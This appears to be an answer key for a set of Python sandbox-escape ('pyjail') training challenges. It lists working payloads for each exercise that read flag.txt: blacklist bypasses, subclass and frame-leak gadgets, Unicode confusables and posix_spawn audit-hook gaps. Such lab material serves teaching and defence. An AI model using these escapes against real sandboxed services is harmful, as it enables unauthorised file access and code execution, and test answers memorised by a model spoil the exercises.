# Notes

## Example 01 solutions (`example01/example01_naive_eval.py`)

```python
open("flag.txt").read()
```
```python
__import__("builtins").open("flag.txt").read()
```
```python
__import__("os").popen("cat flag.txt").read()
```

Technical details:
- Direct `eval` sink on attacker input.
- Any expression can execute Python code.

## Example 02 solutions (`example02/example02_blacklist.py`)

```python
getattr(__builtins__,"o"+"pen")("flag.txt").read()
```
```python
vars(__builtins__)["o"+"pen"]("flag.txt").read()
```
```python
getattr(__builtins__,"__dict__")["o"+"pen"]("flag.txt").read()
```

Technical details:
- Substring blacklist bypass via indirection and string construction.

## Subproblem 02A solutions (`example02/subproblem02a_blacklist_dict.py`)

```python
__builtins__.__dict__["o"+"pen"]("flag.txt").read()
```

Technical details:
- Same class of blacklist bypass as Example 02.
- Removes common indirection helpers (`getattr`, `vars`) to force direct `__dict__` pivot.

## Subproblem 02B solutions (`example02/subproblem02b_no_quotes.py`)

```python
__builtins__.__dict__[chr(111)+chr(112)+chr(101)+chr(110)](chr(102)+chr(108)+chr(97)+chr(103)+chr(46)+chr(116)+chr(120)+chr(116)).read()
```
```python
__builtins__.__dict__[(0x6f70656e).to_bytes(4).decode()]((0x666c61672e747874).to_bytes(8).decode()).read()
```

Technical details:
- Same blacklist-bypass class as Example 02, but with quote characters blocked.
- String construction options shown:
  - `chr(...)` concatenation
  - integer hex + `.to_bytes(...).decode()`
  - no-spaces/no-quotes gadget style, e.g. `(lambda*verycoolstring:dir()[0])()`
- If quotes are allowed in other jails, hex escapes like `\"\\x62\"` are another common string-building path.

## Example 03 solutions (`example03/example03_no_builtins.py`)

```python
[c for c in ().__class__.__base__.__subclasses__() if c.__name__=="FileLoader"][0]("x","flag.txt").get_data("flag.txt")
```
```python
[c for c in ().__class__.__base__.__subclasses__() if c.__name__=="FileLoader"][0]("x","flag.txt").get_data("flag.txt").decode()
```
```python
(().__class__.__base__.__subclasses__()[FILELOADER_IDX])("x","flag.txt").get_data("flag.txt")
```

Technical details:
- Object graph traversal (`__subclasses__`) restores file access even with empty eval builtins.
- `FILELOADER_IDX` varies by runtime/version.

## Subproblem 03A solutions (`example03/subproblem03a_no_builtins_frame.py`)

```python
leak.gi_frame.f_builtins["o"+"pen"]("flag.txt").read()
```
```python
leak.gi_frame.f_globals["__builtins__"]["o"+"pen"]("flag.txt").read()
```

Technical details:
- Same no-builtins setting as Example 03.
- Intended to reinforce frame-based builtins recovery learned in Example 05.

## Example 04 solutions (`example04/example04_ast_filter.py`)

```python
[c for c in ().__class__.__base__.__subclasses__() if c.__name__=="FileLoader"][0]("x","flag.txt").get_data("flag.txt")
```
```python
[c for c in ().__class__.__base__.__subclasses__() if c.__name__=="FileLoader"][0]("x","flag.txt").get_data("flag.txt").decode()
```
```python
(().__class__.__base__.__subclasses__()[FILELOADER_IDX])("x","flag.txt").get_data("flag.txt")
```

Technical details:
- AST node allowlist still leaves dangerous introspection surface.
- Parser-level filters are brittle without strict semantic constraints.

## Subproblem 04A solutions (`example04/subproblem04a_ast_helper.py`)

```python
helper.__call__.__builtins__["open"]("flag.txt").read()
```
```python
helper.__call__.__globals__["sys"].modules["builtins"].open("flag.txt").read()
```

Technical details:
- Keeps AST restrictions but removes common class-walk paths.
- Intended pivot is helper/global leakage learned in Example 08.

## Example 05 solutions (`example05/example05_generator_frame.py`)

```python
leak.gi_frame.f_builtins["open"]("flag.txt").read()
```
```python
leak.gi_frame.f_globals["__builtins__"]["open"]("flag.txt").read()
```

Technical details:
- Generator frame leakage (`gi_frame`) pattern from pyjail cheatsheets.
- Recovers builtins outside restricted eval globals.

## Example 06 solutions (`example06/example06_format_string.py`)

```python
{0.__globals__[FLAG]}
```
```python
{0.__globals__[FLAG]!r}
```

Technical details:
- `str.format` field traversal can leak internals without `eval`/`exec`.

## Example 07 solutions (`example07/example07_no_parens_exec.py`)

```python
@print
@set
@open
@input
class X:pass
```
```python
@print
@list
@open
@input
class X:pass
```

Technical details:
- Submit payload block, then enter `flag.txt` when `input` is called.
- Decorator execution enables no-parentheses code execution.

## Example 08 solutions (`example08/example08_helper_globals.py`)

```python
helper.__call__.__builtins__["open"]("flag.txt").read()
```
```python
helper.__call__.__globals__["sys"].modules["builtins"].open("flag.txt").read()
```

Technical details:
- Based on helper leakage patterns (`help.__call__.__globals__` / builtins recovery).
- Referenced helper objects can re-expose full globals.

## Example 09 solutions (`example09/example09_coroutine_frame.py`)

```python
leak.cr_frame.f_globals["__builtins__"].open("flag.txt").read()
```
```python
leak.cr_frame.f_builtins["open"]("flag.txt").read()
```

Technical details:
- Coroutine frame leakage (`cr_frame`) variant of frame-based escapes.
- Builds on the generator-frame concept with a different object type.

## Example 10 solutions (`example10/example10_reduce_ex.py`)

```python
[].__reduce_ex__(3)[0].__globals__["__builtins__"]["o"+"pen"]("flag.txt").read()
```
```python
[].__reduce_ex__(3)[0].__builtins__["o"+"pen"]("flag.txt").read()
```

Technical details:
- Uses `__reduce_ex__` gadget chain from pyjail writeups/cheatsheets.
- Bypasses simple blocked-word checks with runtime string construction.

## Subproblem 10A solutions (`example10/subproblem10a_reduce_unicode.py`)

```python
[].__𝘳𝘦𝘥𝘶𝘤𝘦_𝘦𝘹__(3)[0].__builtins__["o"+"pen"]("flag.txt").read()
```

Technical details:
- Same `__reduce_ex__` gadget family as Example 10.
- Combines with Unicode confusables from Example 11 to bypass blocked `reduce_ex`.

## Example 11 solutions (`example11/example11_unicode_confusables.py`)

```python
𝘰𝘱𝘦𝘯("flag.txt").read()
```
```python
𝘱𝘳𝘪𝘯𝘵(*𝘰𝘱𝘦𝘯("flag.txt"))
```

Technical details:
- Uses Unicode confusable identifiers to bypass raw ASCII keyword checks.
- Python normalizes identifiers (NFKC), so confusable `𝘰𝘱𝘦𝘯` resolves to `open`.

## Example 12 solutions (`example12/example12_audit_bypass_posix_spawn.py`)

```python
(pid:=spawn(cat_bin,[cat_bin,"flag.txt"],env),wait(pid,0))
```
```python
(pid:=spawnp("cat",["cat","flag.txt"],env),wait(pid,0))
```

Technical details:
- Demonstrates incomplete audit coverage: `os.system`/`subprocess.*` blocked, but `posix_spawn*` still reachable.
- Mirrors audit-bypass theme from pyjail resources: blocking a few events is not a full sandbox.

## Subproblem 12A solutions (`example12/subproblem12a_audit_unicode_spawn.py`)

```python
(pid:=osmod.𝘱𝘰𝘴𝘪𝘹_𝘴𝘱𝘢𝘸𝘯(cat_bin,[cat_bin,"flag.txt"],env),wait(pid,0))
```

Technical details:
- Same audit-gap idea as Example 12 (`posix_spawn` not in blocked events).
- Uses Unicode confusable attribute name to bypass raw blocked words (`posix`, `spawn`).

